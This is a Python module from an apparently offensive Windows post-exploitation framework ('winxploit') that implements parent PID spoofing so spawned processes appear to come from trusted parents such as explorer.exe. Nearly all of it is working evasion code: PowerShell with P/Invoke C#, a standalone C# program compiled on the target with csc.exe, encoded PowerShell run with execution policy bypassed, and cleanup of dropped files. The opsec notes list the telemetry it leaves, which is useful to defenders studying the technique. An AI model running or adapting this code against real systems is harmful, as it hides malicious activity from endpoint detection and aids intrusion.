"""
winxploit.modules.evasion.ppid_spoof - Parent PID Spoofing Module
===================================================================

Spoofs the parent process ID (PPID) of a newly created process to
make it appear as if it was spawned by a different (trusted) parent
process.  This evades detection rules that flag suspicious parent-
child process relationships (e.g., ``cmd.exe`` spawned from
``winword.exe``).

Techniques implemented:

1. **PowerShell-based PPID Spoofing** -- Uses P/Invoke declarations
   to call ``UpdateProcThreadAttribute`` with
   ``PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`` and ``CreateProcess``
   to launch a child process with a spoofed parent.

2. **C#-based PPID Spoofing** -- Compiles and executes a C# assembly
   that performs PPID spoofing using the Windows API directly, which
   is more reliable and avoids PowerShell logging.

Common spoofed parents:
    - ``explorer.exe`` -- User's desktop shell (most legitimate-looking)
    - ``svchost.exe`` -- Generic service host
    - ``RuntimeBroker.exe`` -- UWP broker process
    - ``taskhostw.exe`` -- Task host
    - ``sihost.exe`` -- Shell Infrastructure Host

MITRE ATT&CK: T1134.004 (Access Token Manipulation: Parent PID Spoofing)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import contextlib
import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# PowerShell PPID Spoofing Script
# ---------------------------------------------------------------------------

_PPID_SPOOF_PS = textwrap.dedent(r"""
$PPIDSpoof = @"
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

public class PPIDSpoof {{
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool InitializeProcThreadAttributeList(
        IntPtr lpAttributeList, int dwAttributeCount,
        int dwFlags, ref IntPtr lpSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool UpdateProcThreadAttribute(
        IntPtr lpAttributeList, uint dwFlags,
        IntPtr Attribute, IntPtr lpValue,
        IntPtr cbSize, IntPtr lpPreviousValue,
        IntPtr lpReturnSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool CreateProcess(
        string lpApplicationName, string lpCommandLine,
        IntPtr lpProcessAttributes, IntPtr lpThreadAttributes,
        bool bInheritHandles, uint dwCreationFlags,
        IntPtr lpEnvironment, string lpCurrentDirectory,
        ref STARTUPINFOEX lpStartupInfo,
        out PROCESS_INFORMATION lpProcessInformation);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(uint dwDesiredAccess,
        bool bInheritHandle, int dwProcessId);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);

    [DllImport("kernel32.dll")]
    public static extern void DeleteProcThreadAttributeList(IntPtr lpAttributeList);

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {{
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }}

    [StructLayout(LayoutKind.Sequential)]
    public struct STARTUPINFO {{
        public int cb;
        public IntPtr lpReserved;
        public IntPtr lpDesktop;
        public IntPtr lpTitle;
        public int dwX, dwY, dwXSize, dwYSize;
        public int dwXCountChars, dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput, hStdOutput, hStdError;
    }}

    [StructLayout(LayoutKind.Sequential)]
    public struct STARTUPINFOEX {{
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }}

    public const uint EXTENDED_STARTUPINFO_PRESENT = 0x00080000;
    public const uint CREATE_NO_WINDOW = 0x08000000;
    public const int PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000;
    // PROCESS_CREATE_PROCESS (0x0080) is the minimum permission needed
    // for PPID spoofing.  PROCESS_ALL_ACCESS triggers more EDR alerts.
    public const uint PROCESS_CREATE_PROCESS = 0x0080;

    public static int Spoof(int parentPid, string childCmd) {{
        IntPtr parentHandle = OpenProcess(PROCESS_CREATE_PROCESS, false, parentPid);
        if (parentHandle == IntPtr.Zero) {{
            return -1;
        }}

        IntPtr lpSize = IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
        IntPtr lpAttributeList = Marshal.AllocHGlobal(lpSize);
        InitializeProcThreadAttributeList(lpAttributeList, 1, 0, ref lpSize);

        IntPtr lpParentProcess = Marshal.AllocHGlobal(IntPtr.Size);
        Marshal.WriteIntPtr(lpParentProcess, parentHandle);

        UpdateProcThreadAttribute(
            lpAttributeList, 0,
            (IntPtr)PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            lpParentProcess, (IntPtr)IntPtr.Size,
            IntPtr.Zero, IntPtr.Zero);

        var si = new STARTUPINFOEX();
        si.StartupInfo.cb = Marshal.SizeOf(si);
        si.lpAttributeList = lpAttributeList;

        PROCESS_INFORMATION pi;
        bool success = CreateProcess(
            null, childCmd,
            IntPtr.Zero, IntPtr.Zero, false,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
            IntPtr.Zero, null, ref si, out pi);

        int childPid = -1;
        if (success) {{
            childPid = pi.dwProcessId;
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }}

        DeleteProcThreadAttributeList(lpAttributeList);
        Marshal.FreeHGlobal(lpAttributeList);
        Marshal.FreeHGlobal(lpParentProcess);
        CloseHandle(parentHandle);

        return childPid;
    }}
}}
"@
Add-Type $PPIDSpoof

# Find parent process PID
$parentProcs = Get-Process -Name "{PARENT_PROCESS}" -ErrorAction SilentlyContinue
if (-not $parentProcs -or $parentProcs.Count -eq 0) {{
    Write-Output "PPID_SPOOF_FAILED:Parent process '{PARENT_PROCESS}' not found"
    exit
}}
$parentPid = $parentProcs[0].Id
Write-Output "PPID_SPOOF_PARENT:$parentPid"

# Spawn child with spoofed PPID
$childPid = [PPIDSpoof]::Spoof($parentPid, "{CHILD_COMMAND}")
if ($childPid -gt 0) {{
    Write-Output "PPID_SPOOF_CHILD:$childPid"
    Write-Output "PPID_SPOOF_SUCCESS"
}} else {{
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    Write-Output "PPID_SPOOF_FAILED:CreateProcess failed with error $err"
}}
""").strip()

# C# source for standalone PPID spoofing
_PPID_SPOOF_CS = textwrap.dedent(r"""
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

class PPIDSpoofExe {{
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool InitializeProcThreadAttributeList(
        IntPtr lpAttributeList, int dwAttributeCount,
        int dwFlags, ref IntPtr lpSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool UpdateProcThreadAttribute(
        IntPtr lpAttributeList, uint dwFlags,
        IntPtr Attribute, IntPtr lpValue,
        IntPtr cbSize, IntPtr lpPreviousValue,
        IntPtr lpReturnSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CreateProcess(
        string lpApplicationName, string lpCommandLine,
        IntPtr lpProcessAttributes, IntPtr lpThreadAttributes,
        bool bInheritHandles, uint dwCreationFlags,
        IntPtr lpEnvironment, string lpCurrentDirectory,
        ref STARTUPINFOEX lpStartupInfo,
        out PROCESS_INFORMATION lpProcessInformation);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr OpenProcess(uint dwDesiredAccess,
        bool bInheritHandle, int dwProcessId);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CloseHandle(IntPtr hObject);

    [DllImport("kernel32.dll")]
    static extern void DeleteProcThreadAttributeList(IntPtr lpAttributeList);

    [StructLayout(LayoutKind.Sequential)]
    struct PROCESS_INFORMATION {{
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }}

    [StructLayout(LayoutKind.Sequential)]
    struct STARTUPINFO {{
        public int cb;
        public IntPtr lpReserved;
        public IntPtr lpDesktop;
        public IntPtr lpTitle;
        public int dwX, dwY, dwXSize, dwYSize;
        public int dwXCountChars, dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput, hStdOutput, hStdError;
    }}

    [StructLayout(LayoutKind.Sequential)]
    struct STARTUPINFOEX {{
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }}

    const uint EXTENDED_STARTUPINFO_PRESENT = 0x00080000;
    const uint CREATE_NO_WINDOW = 0x08000000;
    const int PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000;
    // PROCESS_CREATE_PROCESS (0x0080) is the minimum permission needed.
    const uint PROCESS_CREATE_PROCESS = 0x0080;

    static int Main(string[] args) {{
        if (args.Length < 2) {{
            Console.WriteLine("Usage: ppidspoof.exe <parent_name> <child_command>");
            return 1;
        }}

        string parentName = args[0].Replace(".exe", "");
        string childCmd = string.Join(" ", args, 1, args.Length - 1);

        Process[] parents = Process.GetProcessesByName(parentName);
        if (parents.Length == 0) {{
            Console.WriteLine("PPID_SPOOF_FAILED:Parent not found: " + parentName);
            return 1;
        }}

        int parentPid = parents[0].Id;
        Console.WriteLine("PPID_SPOOF_PARENT:" + parentPid);

        IntPtr parentHandle = OpenProcess(PROCESS_CREATE_PROCESS, false, parentPid);
        if (parentHandle == IntPtr.Zero) {{
            Console.WriteLine("PPID_SPOOF_FAILED:Cannot open parent process (need PROCESS_CREATE_PROCESS)");
            return 1;
        }}

        IntPtr lpSize = IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
        IntPtr lpAttributeList = Marshal.AllocHGlobal(lpSize);
        InitializeProcThreadAttributeList(lpAttributeList, 1, 0, ref lpSize);

        IntPtr lpParentProcess = Marshal.AllocHGlobal(IntPtr.Size);
        Marshal.WriteIntPtr(lpParentProcess, parentHandle);

        UpdateProcThreadAttribute(
            lpAttributeList, 0,
            (IntPtr)PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            lpParentProcess, (IntPtr)IntPtr.Size,
            IntPtr.Zero, IntPtr.Zero);

        var si = new STARTUPINFOEX();
        si.StartupInfo.cb = Marshal.SizeOf(si);
        si.lpAttributeList = lpAttributeList;

        PROCESS_INFORMATION pi;
        bool success = CreateProcess(
            null, childCmd,
            IntPtr.Zero, IntPtr.Zero, false,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
            IntPtr.Zero, null, ref si, out pi);

        if (success) {{
            Console.WriteLine("PPID_SPOOF_CHILD:" + pi.dwProcessId);
            Console.WriteLine("PPID_SPOOF_SUCCESS");
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }} else {{
            int err = Marshal.GetLastWin32Error();
            Console.WriteLine("PPID_SPOOF_FAILED:CreateProcess error " + err);
        }}

        DeleteProcThreadAttributeList(lpAttributeList);
        Marshal.FreeHGlobal(lpAttributeList);
        Marshal.FreeHGlobal(lpParentProcess);
        CloseHandle(parentHandle);

        return success ? 0 : 1;
    }}
}}
""").strip()

# Common parent processes for spoofing
_COMMON_PARENTS = {
    "explorer.exe": "Desktop shell -- most common user-mode parent",
    "svchost.exe": "Service host -- common for system services",
    "RuntimeBroker.exe": "UWP broker -- common on Win10/11",
    "taskhostw.exe": "Task host -- runs scheduled tasks",
    "sihost.exe": "Shell Infrastructure Host",
    "dllhost.exe": "COM Surrogate host",
    "backgroundTaskHost.exe": "Background task host",
    "SearchHost.exe": "Windows Search host",
}


class PPIDSpoofModule(BaseModule):
    """Spoof parent process ID for process creation.

    Creates child processes with a spoofed parent PID to evade
    detection rules that flag suspicious parent-child process
    relationships.  Uses ``PROC_THREAD_ATTRIBUTE_PARENT_PROCESS``
    with ``CreateProcess`` to assign an arbitrary parent.
    """

    # -- Module metadata ----------------------------------------------------

    name = "evasion/ppid_spoof"
    description = (
        "Spoof parent PID when creating processes to evade "
        "parent-child process relationship detections"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1134/004/",
        "https://www.ired.team/offensive-security/defense-evasion/parent-pid-spoofing",
        "https://blog.didierstevens.com/2009/11/22/quickpost-selectmyparent-or-playing-with-the-parent-process-id/",
    ]
    mitre_attack = ["T1134.004"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Process creation event (Sysmon EID 1) with spoofed PPID",
        "Sysmon EID 1 logs the *real* ParentProcessId alongside the spoofed one",
        "OpenProcess call on parent (detectable by Sysmon EID 10 ProcessAccess)",
        "PowerShell Add-Type compilation (PowerShell method -- Sysmon EID 1 for csc.exe)",
        "C# compiler invocation (C# method)",
        "Temporary compiled binary (C# method -- Sysmon EID 11 FileCreate)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Instance state -----------------------------------------------------

    _method_used: str
    _parent_pid: int
    _child_pid: int
    _temp_files: list[str]

    def __init__(self) -> None:
        self._method_used = ""
        self._parent_pid = 0
        self._child_pid = 0
        self._temp_files = []
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="PARENT_PROCESS",
            description=(
                "Process name to use as spoofed parent "
                "(e.g., explorer.exe, svchost.exe)"
            ),
            option_type=OptionType.STRING,
            required=True,
            default="explorer.exe",
        )
        self.register_option(
            name="CHILD_COMMAND",
            description="Command line for the child process to execute",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\ppid_test.txt",
        )
        self.register_option(
            name="METHOD",
            description="Implementation method to use",
            option_type=OptionType.ENUM,
            required=True,
            default="powershell",
            choices=["powershell", "csharp"],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if PPID spoofing is possible."""
        try:
            parent = self.get_option("PARENT_PROCESS")
            parent_name = parent.replace(".exe", "")

            # Check if the parent process exists
            stdout, _, rc = await self._exec(
                session,
                f'powershell.exe -NoProfile -NonInteractive -Command "'
                f"Get-Process -Name '{parent_name}' -ErrorAction SilentlyContinue | "
                f"Select-Object -First 1 | ForEach-Object {{ "
                f"Write-Output ('PID:' + $_.Id + ' Name:' + $_.ProcessName) }}"
                f'"',
            )

            if "PID:" in (stdout or ""):
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        f"Parent process '{parent}' found: {(stdout or '').strip()}. "
                        "PPID spoofing is applicable."
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.5,
                details=(
                    f"Parent process '{parent}' not found. "
                    "PPID spoofing may still work if the process starts later."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"PPID spoof check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute PPID spoofing to create a child process."""
        start_time = datetime.now(UTC)
        method = self.get_option("METHOD")
        parent_process = self.get_option("PARENT_PROCESS")
        child_command = self.get_option("CHILD_COMMAND")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  PARENT PID SPOOFING")
        output_lines.append("=" * 70)
        output_lines.append("")

        # Sanitize user-controlled inputs
        try:
            sanitize_command_arg(parent_process)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Invalid PARENT_PROCESS option: {exc}",
                output="\n".join(output_lines),
            )

        try:
            sanitize_command_arg(child_command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Invalid CHILD_COMMAND option: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append(f"[*] Parent process: {parent_process}")
        output_lines.append(f"[*] Child command:  {child_command}")
        output_lines.append(f"[*] Method:         {method}")
        output_lines.append("")

        # List available parent processes
        output_lines.append("[*] Common spoofing targets:")
        for name, desc in _COMMON_PARENTS.items():
            marker = " <-- selected" if name.lower() == parent_process.lower() else ""
            output_lines.append(f"    {name:<30} {desc}{marker}")
        output_lines.append("")

        # Verify parent process exists
        parent_name = parent_process.replace(".exe", "")
        stdout, _, rc = await self._exec(
            session,
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"Get-Process -Name '{parent_name}' -ErrorAction SilentlyContinue | "
            f"Select-Object -First 1 | ForEach-Object {{ "
            f"Write-Output ('PID:' + $_.Id) }}"
            f'"',
        )

        if "PID:" not in (stdout or ""):
            return ModuleResult.failure(
                error=f"Parent process '{parent_process}' not found on target",
                output="\n".join(output_lines),
            )

        parent_pid_str = (stdout or "").strip().split(":")[-1].strip()
        output_lines.append(f"[+] Parent process found: PID {parent_pid_str}")
        output_lines.append("")

        try:
            if method == "powershell":
                success = await self._spoof_powershell(
                    session, parent_process, child_command,
                    output_lines, artifacts,
                )
            elif method == "csharp":
                success = await self._spoof_csharp(
                    session, parent_process, child_command,
                    output_lines, artifacts,
                )
            else:
                return ModuleResult.failure(
                    error=f"Unknown method: {method}",
                    output="\n".join(output_lines),
                )

            if not success:
                return ModuleResult.failure(
                    error="PPID spoofing failed",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"PPID spoofing execution failed: {exc}",
                output="\n".join(output_lines),
            )

        # Verify the child process
        if self._child_pid > 0:
            output_lines.append("")
            output_lines.append("[*] Verifying child process ...")
            verify_stdout, _, _ = await self._exec(
                session,
                f'powershell.exe -NoProfile -NonInteractive -Command "'
                f"Get-Process -Id {self._child_pid} -ErrorAction SilentlyContinue | "
                f"ForEach-Object {{ Write-Output ('Name:' + $_.ProcessName + "
                f"' PPID:' + (Get-CimInstance Win32_Process -Filter "
                f"\\\"ProcessId=$($_.Id)\\\" -ErrorAction SilentlyContinue).ParentProcessId) }}"
                f'"',
            )
            if verify_stdout and verify_stdout.strip():
                output_lines.append(f"[+] Child process verified: {verify_stdout.strip()}")
            else:
                output_lines.append("[*] Child process may have already exited")

        # Clean up temp files
        for temp_file in self._temp_files:
            await self._exec(session, f'del /f /q "{temp_file}" 2>nul')

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PPID SPOOFING COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "method": self._method_used,
                "parent_process": parent_process,
                "parent_pid": self._parent_pid,
                "child_command": child_command,
                "child_pid": self._child_pid,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1134.004"],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Method Implementations
    # ======================================================================

    async def _spoof_powershell(
        self,
        session: Any,
        parent_process: str,
        child_command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Perform PPID spoofing using PowerShell P/Invoke."""
        output_lines.append("[*] Method: PowerShell P/Invoke PPID Spoofing")

        parent_name = parent_process.replace(".exe", "")
        ps_script = _PPID_SPOOF_PS.replace(
            "{PARENT_PROCESS}", parent_name
        ).replace(
            "{CHILD_COMMAND}", child_command.replace('"', '\\"')
        )

        encoded = await self._encode_ps_command(session, ps_script)
        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "PPID_SPOOF_SUCCESS" in (stdout or ""):
            # Parse PIDs from output
            for line in (stdout or "").splitlines():
                line = line.strip()
                if line.startswith("PPID_SPOOF_PARENT:"):
                    with contextlib.suppress(ValueError, IndexError):
                        self._parent_pid = int(line.split(":")[1])
                elif line.startswith("PPID_SPOOF_CHILD:"):
                    with contextlib.suppress(ValueError, IndexError):
                        self._child_pid = int(line.split(":")[1])

            output_lines.append("[+] PPID spoofing successful!")
            output_lines.append(f"[+] Parent PID: {self._parent_pid} ({parent_process})")
            output_lines.append(f"[+] Child PID:  {self._child_pid}")
            output_lines.append(f"[+] Child Cmd:  {child_command}")
            self._method_used = "powershell"

            artifacts.append(Artifact(
                artifact_type="memory",
                path=f"Process PID {self._child_pid}",
                action=ArtifactAction.CREATED,
                description=(
                    f"Process created with spoofed PPID "
                    f"(parent={parent_process} PID={self._parent_pid}, "
                    f"child PID={self._child_pid})"
                ),
            ))
            return True

        error = (stderr or stdout or "unknown error").strip()
        output_lines.append(f"[-] PowerShell PPID spoofing failed: {error}")
        return False

    async def _spoof_csharp(
        self,
        session: Any,
        parent_process: str,
        child_command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Perform PPID spoofing by compiling and executing C# code."""
        output_lines.append("[*] Method: C# Compiled PPID Spoofing")
        staging_dir = r"C:\Windows\Temp"

        # Find csc.exe
        csc_path = await self._find_csc(session)
        if not csc_path:
            output_lines.append("[-] C# compiler (csc.exe) not found")
            output_lines.append("[*] Falling back to PowerShell method ...")
            return await self._spoof_powershell(
                session, parent_process, child_command,
                output_lines, artifacts,
            )

        output_lines.append(f"[*] C# compiler: {csc_path}")

        # Write C# source
        cs_path = f"{staging_dir}\\wx_ppid.cs"
        exe_path = f"{staging_dir}\\wx_ppid.exe"

        cs_content = _PPID_SPOOF_CS
        escaped = cs_content.replace("'", "''")
        write_cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"Set-Content -Path '{cs_path}' -Value '{escaped}' -Force; "
            f"if (Test-Path '{cs_path}') {{ Write-Output 'WRITE_SUCCESS' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, write_cmd)
        if "WRITE_SUCCESS" not in (stdout or ""):
            output_lines.append("[-] Failed to write C# source file")
            return False

        self._temp_files.append(cs_path)
        self._temp_files.append(exe_path)

        # Compile
        output_lines.append("[*] Compiling PPID spoofing binary ...")
        _, stderr, rc = await self._exec(
            session,
            f'"{csc_path}" /nologo /out:"{exe_path}" "{cs_path}" 2>nul',
        )

        if rc != 0:
            output_lines.append(f"[-] Compilation failed: {(stderr or '').strip()}")
            return False

        output_lines.append("[+] Binary compiled successfully")
        artifacts.append(Artifact(
            artifact_type=ArtifactType.FILE,
            path=exe_path,
            action=ArtifactAction.CREATED,
            cleanup_command=f'del /f /q "{exe_path}"',
            description="PPID spoofing compiled binary",
        ))

        # Execute
        parent_name = parent_process.replace(".exe", "")
        output_lines.append("[*] Executing PPID spoof ...")
        stdout, stderr, rc = await self._exec(
            session,
            f'"{exe_path}" {parent_name} {child_command}',
        )

        if "PPID_SPOOF_SUCCESS" in (stdout or ""):
            for line in (stdout or "").splitlines():
                line = line.strip()
                if line.startswith("PPID_SPOOF_PARENT:"):
                    with contextlib.suppress(ValueError, IndexError):
                        self._parent_pid = int(line.split(":")[1])
                elif line.startswith("PPID_SPOOF_CHILD:"):
                    with contextlib.suppress(ValueError, IndexError):
                        self._child_pid = int(line.split(":")[1])

            output_lines.append("[+] PPID spoofing successful!")
            output_lines.append(f"[+] Parent PID: {self._parent_pid} ({parent_process})")
            output_lines.append(f"[+] Child PID:  {self._child_pid}")
            output_lines.append(f"[+] Child Cmd:  {child_command}")
            self._method_used = "csharp"

            artifacts.append(Artifact(
                artifact_type="memory",
                path=f"Process PID {self._child_pid}",
                action=ArtifactAction.CREATED,
                description=(
                    f"Process created with spoofed PPID via C# "
                    f"(parent={parent_process} PID={self._parent_pid}, "
                    f"child PID={self._child_pid})"
                ),
            ))
            return True

        error = (stderr or stdout or "unknown error").strip()
        output_lines.append(f"[-] C# PPID spoofing failed: {error}")
        return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _find_csc(self, session: Any) -> str | None:
        """Find the C# compiler on the target."""
        cmd = (
            'dir /s /b "C:\\Windows\\Microsoft.NET\\Framework64\\csc.exe" 2>nul'
        )
        stdout, _, rc = await self._exec(session, cmd)
        if rc == 0 and (stdout or "").strip():
            paths = [p.strip() for p in stdout.strip().splitlines() if p.strip()]
            if paths:
                return paths[-1]

        # Try 32-bit
        cmd32 = (
            'dir /s /b "C:\\Windows\\Microsoft.NET\\Framework\\csc.exe" 2>nul'
        )
        stdout2, _, rc2 = await self._exec(session, cmd32)
        if rc2 == 0 and (stdout2 or "").strip():
            paths = [p.strip() for p in stdout2.strip().splitlines() if p.strip()]
            if paths:
                return paths[-1]

        return None

    async def _encode_ps_command(self, session: Any, script: str) -> str | None:
        """Base64 encode a PowerShell script for -EncodedCommand."""
        safe_script = script.replace("'", "''").replace("\n", "; ")
        cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"$bytes = [System.Text.Encoding]::Unicode.GetBytes('{safe_script}'); "
            f"[Convert]::ToBase64String($bytes)"
            f'"'
        )
        stdout, _, rc = await self._exec(session, cmd)
        if rc == 0 and stdout and stdout.strip():
            encoded = stdout.strip().split("\n")[0].strip()
            if len(encoded) > 10:
                return encoded
        return None

    @staticmethod
    def _escape_ps(script: str) -> str:
        """Escape a PowerShell script for embedding in a cmd /c command."""
        return script.replace('"', '\\"').replace("\n", "; ")

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
